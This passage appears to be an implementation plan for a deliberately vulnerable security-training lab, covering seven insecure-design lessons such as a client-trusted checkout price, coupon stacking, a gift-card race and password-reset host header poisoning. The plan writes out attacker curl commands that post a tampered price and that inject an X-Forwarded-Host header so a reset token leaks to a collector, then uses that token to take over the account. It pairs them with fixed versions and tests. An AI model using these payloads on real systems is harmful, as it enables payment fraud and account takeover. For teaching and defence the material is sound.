  `test/unit/lesson-quotes.test.ts` (R16), `test/unit/demo-budget.test.ts` (unchanged count until Task 3).
- Create `test/unit/shop-a04.test.ts`, `test/browser/a04-insecure-design.spec.ts` (an empty case table).

**Interfaces:**
- Produces (helpers): `A04_TARGETS` (id → target), `a04Base(id, mode): string` (with the trailing slash),
  `A04_SHOP_SEED` (the gift cards, the coupon, the history line), `resetA04Shop()` (empties `nordvik_a04`'s order,
  payment, coupon-application and store-credit tables, writes the seeds back, and deletes `points_grants` whose
  `scope` starts with `points-after-refund/` through `clubShell`), `resetA04Portal()` (= `resetA07Portal()`; the collector's
  log is left as it is, and `reset-loot.py` takes the newest token), and
  `shopJarSignIn(id, mode, jar = "~/<mode>.jar")`.
- Produces (shop): `CatalogueItem`, `NewOrder { customer; lines: { slug; name; qty; unitPrice }[]; charged;
  status; payment; points? }`, `A04Order`, `a04Storefront`, `screenOrder`.

- [ ] **Step 1: Failing tests.** Unit: `itemOf` returns 1 290 for `wool-blanket` against a fake pool; `orderPage`
  writes a negative total as "−226 kr" and escapes a line name; `ordersPage` with none says "No orders yet."; the
  screening hook answers 404 off loopback. Stack (in `shop-a04`'s stack half, `test/stack/a04-plumbing.test.ts`):
  `nordvik_a04` exists with R2's tables; an order placed in one scope is absent from another's Orders;
  `orders/<another customer's id>` is a 404; `resetA04Shop` restores the card to 500.
- [ ] **Step 2:** run → FAIL. **Step 3:** implement. **Step 4:** `npm run check`; under the lock,
  `docker compose up -d --build --force-recreate --wait mysql shop` and the plumbing stack file → PASS.
- [ ] **Step 5: Commit** "A04 plumbing: the shop's lesson module, orders and the nordvik_a04 schema".

### Task 3: `client-trusted-price`

**Files:** `targets/shop/src/variants/client-trusted-price/{vulnerable,naive,fixed}.ts` (R4) and `checkout.ts` (the
`checkout` page: the blanket, 1 290 kr, the hidden fields and "Place order"; the POST; the "basket changed" answer);
`targets/shop/src/variants/index.ts`; `content/A04/price-integrity/client-trusted-price.md`;
`test/stack/a04-client-trusted-price.test.ts`.

**Interfaces:** Consumes `a04Storefront` (`landing: "checkout"`), `itemOf`, `placeOrder`. Produces
`PriceForm`, `Charge`, `chargeFor` (R4).

**Demo fences** (16 in all, 6 distinct; `copy: 1`):

| part | kind | text |
|---|---|---|
| V | victim | `anna.berg` (`customer`) · `midsommar-pole-7` (`secret`, submit `default`) → Checkout, 1 290 kr |
| V | attacker-terminal | R14's sign-in into `~/vulnerable.jar` |
| V | attacker-terminal | `curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -b ~/vulnerable.jar -d 'item=wool-blanket&qty=1&price=1' http://10.68.0.11:3000/v/client-trusted-price/vulnerable/checkout` → `303 …/orders/5001` |
| V | victim-link | `orders` (1 kr) |
| N | victim ×2, terminal sign-in, the `price=1` curl (`400`, "basket changed"), the curl with `price=1290&total=1` (303), `orders` (charged 1 kr) | 6 |
| F | victim ×2, terminal sign-in, the `total=1` curl (303, charged 1 290 kr), `orders` | 5 |

- [ ] **Step 1: Failing tests:** the landing table, read from Orders' charged column; Fixed's own page form (fields
  as the page renders them) charges 1 290 kr; `qty=11`, `price=-1`, `price=1e3` and a 2 000 001 total answer
  "basket changed" in every mode; "lands, Reset, lands again" (Review Focus 1); unit: each mode's `chargeFor`.
- [ ] **Step 2:** FAIL. **Step 3:** implement and mark the files. `demo-budget` → 76. **Step 4:** `npm run check`;
  rebuild the shop under the lock; the stack file and a browser row (Orders shows "1 kr" for the blanket) → PASS.
- [ ] **Step 5: Commit** "A04 client-trusted price: the checkout charges the price the browser posts".

### Task 4: `negative-quantity`

**Files:** `targets/shop/src/variants/negative-quantity/{vulnerable,naive,fixed}.ts` (R5) and `basket.ts` (the
`basket` page, the quantity parse, the order and its confirmation); `variants/index.ts`;
`content/A04/price-integrity/negative-quantity.md`; `test/stack/a04-negative-quantity.test.ts`.

**Interfaces:** Consumes Task 2's module (`landing: "basket"`). Produces `Line { slug; qty; unitPrice }`,
`checkQuantities` (R5).

**Demo fences** (10 in all, 4 distinct; `copy: 3`; all in the Victim pane):
- V: `anna.berg`, `midsommar-pole-7`, then `-4` (field `qty-pot`, submit `default`) → the confirmation, "Total −226
  kr · we refund 226 kr to your card".
- N: sign-in (2), `-4` ("The order total can't be negative."), `-3` (153 kr).
- F: sign-in (2), `-3` ("Quantities are 0 to 10.").

- [ ] **Step 1: Failing tests:** the landing table (the order's lines and charged in the database and on the page);
  Fixed: `2` orders 2 580 + 379; `0` on the pot drops the line; `abc`, `1.5`, `-1000` answer "Enter a whole number."
  in every mode; "lands, Reset, lands again". Browser row: the confirmation's "−226 kr".
- [ ] **Step 2–4** as Task 3. `demo-budget` → 77.
- [ ] **Step 5: Commit** "A04 negative quantity: one line of an order pays for another".

### Task 5: `coupon-stacking`

**Files:** `targets/shop/src/variants/coupon-stacking/{vulnerable,naive,fixed}.ts` (R6) and `basket.ts` (the
`basket` page with its coupon field and applied lines, `POST basket/coupon`, the 10-coupon cap, "Place order"
clearing the applied coupons); `variants/index.ts`; `content/A04/promotions/coupon-stacking.md`;
`test/stack/a04-coupon-stacking.test.ts`.

**Interfaces:** Produces `Coupon { id; code; amount }`, `couponKey` (R6).

**Demo fences** (17 in all, 6 distinct; `copy: 3`; all in the Victim pane, field `coupon`, submit `apply`):
- V: sign-in (2), `WELCOME-300` ×4 → "Total 90 kr".
- N: sign-in (2), `WELCOME-300`, `WELCOME-300` (409), `welcome-300`, `Welcome-300`, `wELCOME-300` → 90 kr.
- F: sign-in (2), `WELCOME-300`, `welcome-300` (409) → 990 kr.

- [ ] **Step 1: Failing tests:** the landing table; an unknown code answers "We don't know that code." in every
  mode; the eleventh application answers "A basket takes at most 10 coupons."; Fixed: 20 parallel `welcome-300`
  posts leave exactly one application (the unique key, no race); placing an order clears the applications;
  "lands, Reset, lands again". Browser row: the basket's "Total 90 kr" after the four typed codes.
- [ ] **Step 2–4.** `demo-budget` → 78.
- [ ] **Step 5: Commit** "A04 coupon stacking: a single-use coupon applied again and again".

### Task 6: `checkout-step-skip`

**Files:** `targets/shop/src/variants/checkout-step-skip/{vulnerable,naive,fixed}.ts` (R7) and `checkout.ts` (the
`basket`, `checkout/pay` GET and POST as Fjordpay's page, `checkout/confirm`, `a04_payments`);
`variants/index.ts`; `content/A04/workflow/checkout-step-skip.md`; `test/stack/a04-checkout-step-skip.test.ts`.

**Interfaces:** Consumes `luhn` from `variants/script-without-sri/checkout.ts`. Produces `PendingOrder { id;
customer; charged }`, `Payments`, `confirmPayment` (R7).

**Demo fences** (14 in all, 6 distinct; `copy: 1`; all in the Victim pane):
- V: sign-in (2), `victim-link` `checkout/pay` (Fjordpay, "Pay 1 290 kr"), `victim-link` `checkout/confirm`
  ("Thank you! Order #5001 is placed.").
- N: sign-in (2), `checkout/pay`, `checkout/confirm` ("Your payment was not completed."),
  `checkout/confirm?status=paid` (placed).
- F: sign-in (2), `checkout/pay`, `checkout/confirm?status=paid` ("We haven't received your payment yet."),
  `4111 1111 1111 1111` (field `cardnumber`, submit `default`) → placed.

- [ ] **Step 1: Failing tests:** the landing table (status and payment in the database and on Orders); a payment
  for another order or a smaller amount doesn't confirm in Fixed; a card failing Luhn answers "Check the card
  number." and records nothing; confirm with no pending order answers "Your basket is empty."; reloading
  `checkout/pay` keeps one pending order; "lands, Reset, lands again". Browser row: Orders' "Placed · Paid by card"
  in Vulnerable.
- [ ] **Step 2–4.** `demo-budget` → 79.
- [ ] **Step 5: Commit** "A04 checkout step skip: the confirm page trusts that payment happened".

### Task 7: `points-after-refund`

**Files:** `targets/shop/src/a02/club-ledger.ts` (`revokePoints`, R8);
`targets/shop/src/variants/points-after-refund/{vulnerable,naive,fixed}.ts` and `club.ts` (the `club` page, the
buy, the order page's return form, the refund, store credit); `variants/index.ts`;
`content/A04/loyalty/points-after-refund.md`; `test/unit/club-ledger.test.ts`;
`test/stack/a04-points-after-refund.test.ts`.

**Interfaces:** Consumes `grantPoints`, `pointsOf`. Produces `revokePoints(club, scope, member, points, reason):
Promise<void>` (whole number 1..`MAX_GRANT_POINTS`, stored negative), `RefundedOrder { id; customer; charged;
points }`, `ClubPoints`, `onRefund` (R8).

**Demo fences** (14 in all, 4 distinct; `copy: 3`; all in the Victim pane):
- V: sign-in (2) → Club, 4 120 points; `1` (field `qty`, submit `default`) → order page "+1 290 Club points";
  `Changed my mind` (field `reason`, submit `card`) → Club: "Refunded 1 290 kr to your card", 5 410 points.
- N: sign-in (2), `1`, `Changed my mind` (submit `card`: 4 120, "1 290 Club points were taken back"), `1`,
  `Changed my mind` (submit `credit`: 5 410, store credit 1 290 kr).
- F: sign-in (2), `1`, `Changed my mind` (submit `credit`: 4 120, credit 1 290 kr, points taken back).

- [ ] **Step 1: Failing tests:** unit: `revokePoints` bounds, the shared grant cap, `pointsOf` after a revoke. Stack:
  the landing table (points from `pointsOf`, store credit, order status); refunding an order twice (two parallel
  posts) refunds and revokes once in every mode; another customer's order id is a 404; the scope's grants never
  change `key-in-bundle/<mode>`'s points; "lands, Reset, lands again". Browser row: the Club's 5 410 after the card
  refund.
- [ ] **Step 2–4.** `demo-budget` → 80.
- [ ] **Step 5: Commit** "A04 points after refund: Club points a refund never takes back".

### Task 8: `gift-card-race`

**Files:** `targets/shop/src/variants/gift-card-race/{vulnerable,naive,fixed}.ts` (R9) and `giftcard.ts` (the
`giftcard` page, `POST buy`, the `GiftCards` store over `a04_giftcards`, the history); `variants/index.ts`;
`content/A04/race-conditions/gift-card-race.md`; `test/stack/a04-gift-card-race.test.ts`.

**Interfaces:** Consumes `screenOrder`, `placeOrder`, the session token (`tokenOf`). Produces `GiftCards`, `Paid`,
`payWithGiftCard` (R9).

**Demo fences** (17 in all, 8 distinct; `copy: 1`):
- V: sign-in (2) → the card, 500 kr; R14's sign-in into `~/vulnerable.jar`; spike 1.1's parallel fence → two `303`;
  `victim-link` `giftcard` → 51 kr, two −449 lines.
- N: sign-in (2); the jar sign-in; the parallel fence (`303`, `409`); the sign-in into `~/naive-2.jar`; the
  two-jar `--next` fence (two `303`); `giftcard`.
- F: sign-in (2); the two jar sign-ins as one `for j in fixed fixed-2` fence; the two-jar fence (`303`, `402`);
  `giftcard` (51 kr, one line).

- [ ] **Step 1: Failing tests:** the landing table; **Review Focus 2**: each of the four outcomes 50 times with the
  parallel page-load loop, asserting 50/50 and 0/50 (the file's own timeout raised accordingly, about 2 minutes);
  Fixed: a single honest purchase leaves 51 kr; with the screening hook failing, the card is credited back and no
  order exists; Naive's lock is free again after a failed screening; a wrong card code answers "We don't know that
  gift card." in every mode; "lands, Reset, lands again". Browser row: the card page's 51 kr and two lines.
- [ ] **Step 2–4.** `demo-budget` → 81.
- [ ] **Step 5: Commit** "A04 gift card race: one balance spent twice by two requests at once".

### Task 9: `reset-host-poisoning`, the bot's mail click and the widened links

**Files:**
- `targets/portal/src/variants/predictable-reset-token/reset-link.ts` (R10's optional `LinkOrigin`);
- `targets/portal/src/variants/reset-host-poisoning/{vulnerable,naive,fixed}.ts` (each exports
  `linkOrigin: LinkOrigin` and its router) and `variants/index.ts`;
- `mail/src/views.ts` (`linkify`, R12); `test/unit/mail-linkify.test.ts`;
- `packages/trace/src/victim.ts` (R11), `victim/src/actions.ts`, `victim/src/server.ts` (the `mail` port and
  forwarder), `docker-compose.yml` (the victim's `MAIL_PORT`), and the victim-action unit test;
- `attacker/tools/reset-loot.py`, `attacker/tools/portal_reset.py` (R13), `test/unit/attacker-tools.test.ts`;
- `content/A04/reset-links/host-header-poisoning.md`; `test/stack/a04-reset-host-poisoning.test.ts`.

**Interfaces:** Produces `type LinkOrigin = (req: Request) => string`,
`resetLinkRouter(deps: PortalDeps, t: ResetTokens, linkOrigin?: LinkOrigin): Router`, the victim action
`erik-opens-reset-mail`, and `reset-loot.py <mode> <new password>`.

**Demo fences** (16 in all, 10 distinct; `copy: 3`):

| part | kind | text |
|---|---|---|
| V | attacker-terminal | `curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-Host: {{collector}}/oob/vulnerable' -d customer=erik.lund http://10.68.0.12:3000/v/reset-host-poisoning/vulnerable/reset` → `200` |
| V | victim-mail | `erik.lund@nordvik.example` |
| V | victim | `kanelbulle-88` (field `secret`, submit `default`) → the mail's link to `http://127.0.0.1:8091/oob/vulnerable/…` |
| V | victim-bot | `erik-opens-reset-mail` |
| V | attacker-web | `loot/oob` (the path with `?token=`) |
| V | attacker-terminal | `/opt/tools/reset-loot.py vulnerable taken-over-4` |
| V | victim-link · victim · victim | `login`, `erik.lund` (`customer`), `taken-over-4` (`secret`, submit) → "Welcome back, Erik Lund" |
| N | terminal ×2, victim-mail, victim | the plain curl; the curl with `X-Forwarded-Host: 127.0.0.1:8082@{{collector}}/oob/naive`; the mailbox: the genuine link, then the newest, poisoned one |
| F | terminal, victim-mail, victim | the `@` curl; the mailbox: the genuine link only |

The Naive part stops at the poisoned mail to keep the Demo within R1; its Why says the rest goes as in Vulnerable,
and the stack test proves it.

- [ ] **Step 1: Failing tests:**
  - stack, the landing table: the mail texts (`readMailbox`), the bot's result (`ok`, its final URL on
    `127.0.0.1:8091`), Callbacks · `<mode>`, `reset-loot.py`'s line, and Erik's sign-in with the new password;
  - Naive's bypass through to Erik's sign-in (the bot, `reset-loot.py naive`, the sign-in);
  - Fixed: both headers give `http://127.0.0.1:8082/v/reset-host-poisoning/fixed/reset/choose?token=`, and Erik's
    own link changes his password;
  - Review Focus 4: a Vulnerable reset through the gateway (no `X-Forwarded-Host`) mails the 8082 link;
    `predictable-reset-token`'s stack file passes unchanged;
  - the bot with no reset mail answers `ok: false` with "no reset mail for this mode";
  - "lands, Reset, lands again";
  - unit: `linkify` links `http://127.0.0.1:8082@127.0.0.1:8091/x` and `https://example.org/a`, not
    `javascript:alert(1)`, and stops at `"`, `<` and whitespace; `parseVictimCommand("erik-opens-reset-mail")` and
    its refusal of a path; `reset-loot.py`'s line budget and its "no token for naive" line on an empty log.
- [ ] **Step 2:** FAIL. **Step 3:** implement and mark the files. `demo-budget` → 82. **Step 4:** `npm run check`;
  under the lock rebuild `portal mail victim attacker` with `--force-recreate`; this file, A07's
  `predictable-reset-token` stack file and the mailbox browser cases → PASS. Browser row: Erik's Overview after the
  stage's Vulnerable part.
- [ ] **Step 5: Commit** "A04 reset host poisoning: the reset mail's link built from a request header".

### Task 10: Every Fixed against every payload

**Files:** Create `test/stack/a04-fixed-matrix.test.ts`. Modify Fixed files only for what it finds.

- [ ] **Step 1: Write it.** For each lesson, every Vulnerable and Naive payload (the fences, picked with
  `demoFence`) against its Fixed mode: each answer is the Fixed refusal from the landing table, and the honest use
  (Review Focus 3) still works afterwards. Then a sweep over every Fixed base after the whole matrix: no Fixed order
  charged below its catalogue total, no Fixed gift card below 0 or with more debits than its balance allows, no
  Fixed basket with two applications of one coupon, no Fixed placed order without a captured payment, Fixed Club
  points back at 4 120 after every refund, and no `/oob/fixed/v/reset-host-poisoning/` line on Callbacks · fixed.
- [ ] **Step 2:** run it; a failure is a Fixed bug: a failing test in the lesson's own file, the fix, a re-run.
- [ ] **Step 3:** `semgrep scan --config p/default --severity ERROR --error --metrics off` on the A04 folders → no
  findings; with `--disable-nosem`, every report is a marked line.
- [ ] **Step 4: Commit** "A04: every Fixed mode refuses every lesson's payload".

### Task 11: Docs, standards, screenshots and the whole suite

**Files:**
- `README.md`: the seven lessons; screenshots with captions (the 1 kr order, the −226 kr confirmation, the 90 kr
  basket, the Club after a refund, the gift card at 51 kr, Erik's poisoned reset mail); the victim bot's new action.
- `CHANGELOG.md`: "A04 Insecure Design: 7 lessons" under Unreleased, plus Fjordpost Mail's links and the bot's
  mail click.
- `CLAUDE.md`: Status (A04 live), Layout (`targets/shop/src/a04/`, the variant folders, `nordvik_a04`, the A04
  lesson-quotes directories, `reset-loot.py`), the victim's mail forwarder, and an "A04 rules" paragraph (R2, R3,
  R6, R9, R10, R12).
- `SECURITY.md`: the victim bot's mail forwarder; mail links every URL; the reset lesson's direct path to the
  portal.
- `docs/backlog.md`: R17 pauses if any; accepted items (a manual click on a collector link in the Victim pane shows
  the browser's refusal; the constant baskets of R3; the 600 ms screening constant); remove the A04 planning note.
- `.claude-standards`: each new vulnerable file and its Semgrep result.
- `docs/screenshots/*`. **No version bump** (R16).

- [ ] **Step 1:** Semgrep on the whole repo → no findings.
- [ ] **Step 2:** `npm run check`. Then, holding the lock with no presenter tab open:
  `docker compose --profile a06 --profile a08 down && docker compose --profile a06 --profile a08 up -d --build --wait && npm run test:stack && npm run test:browser`
  → all PASS. Note the run time and that the shared stack runs a04's images.
- [ ] **Step 3:** Retake the screenshots (1280 px, light) and update the grid.
- [ ] **Step 4:** Present each A04 lesson once on the stage in Chromium at 1280×800 and 1920×950 (the Vulnerable
  part, then the fix slide), then Naive and Fixed on the lesson page; Reset between runs as each What says.
- [ ] **Step 5: Commit** "Document the A04 Insecure Design lessons".

---

## Owner decisions (flagged, not decided)

Nothing here widens containment, and nothing built depends on these.

- **O1. The poisoned header carries the collector's `/oob/<mode>` prefix** (R10), because the Callbacks page lists
  only that path. A collector that logs every path would let the header be a bare host, as a real attacker's would.
- **O2. Fjordpost Mail links every URL** (R12). The alternative is linking only the portal's port and the
  collector's, which keeps the presenter's Victim pane from showing a refused frame on a manual click.
- **O3. The design's "jacket" is the wool blanket** (R2): adding a product changes A03's listings.
- **Carried over, unchanged:** the four paused A03 lessons, `log4shell`, and A08's O1–O3.
